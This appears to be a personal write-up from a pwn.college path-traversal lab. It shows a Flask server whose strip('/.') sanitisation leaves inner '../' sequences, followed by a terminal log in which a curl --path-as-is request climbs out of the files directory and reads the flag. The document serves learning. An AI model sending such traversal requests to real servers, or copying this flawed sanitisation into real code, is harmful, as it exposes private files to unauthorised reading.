In Python, `.strip('./')` is a method used to remove leading and trailing characters from a string. Specifically, it removes any combination of dots (`.`) and forward slashes (`/`) from the **very beginning** and the **very end** of the string.
![[Pasted image 20260709221612.png]]

![[Pasted image 20260709221921.png]]




hacker@web-security~path-traversal-2:/challenge/files/fortunes$ cat /challenge/server
#!/usr/bin/exec-suid -- /usr/bin/python3 -I

import flask
import os

app = flask.Flask(__name__)


@app.route("/data", methods=["GET"])
@app.route("/data/<path:path>", methods=["GET"])
def challenge(path="index.html"):
    requested_path = app.root_path + "/files/" + path.strip("/.")
    print(f"DEBUG: {requested_path=}")
    try:
        return open(requested_path).read()
    except PermissionError:
        flask.abort(403, requested_path)
    except FileNotFoundError:
        flask.abort(404, f"No {requested_path} from directory {os.getcwd()}")
    except Exception as e:
        flask.abort(500, requested_path + ":" + str(e))


app.secret_key = os.urandom(8)
app.config["SERVER_NAME"] = f"challenge.localhost:80"
app.run("challenge.localhost", 80)
hacker@web-security~path-traversal-2:/challenge/files/fortunes$ curl -path-as-is http://challenge.localhost/data/fortunes/../../../
<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>
hacker@web-security~path-traversal-2:/challenge/files/fortunes$ ls /
bin   challenge  etc   home  lib32  libx32  mnt  opt   root  sbin  sys  usr
boot  dev        flag  lib   lib64  media   nix  proc  run   srv   tmp  var
hacker@web-security~path-traversal-2:/challenge/files/fortunes$ ls /challenge/
DESCRIPTION.md  files  server
hacker@web-security~path-traversal-2:/challenge/files/fortunes$ curl -path-as-is http://challenge.localhost/data/fortunes/../../../flag
<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>
hacker@web-security~path-traversal-2:/challenge/files/fortunes$ curl --path-as-is http://challenge.localhost/data/fortunes/../../../flag
pwn.college{AbKMVOAayH941I_Q7RIuYYm_i81.QXyYTN2wyMwkDM2EzW}
hacker@web-security~path-traversal-2:/challenge/files/fortunes$
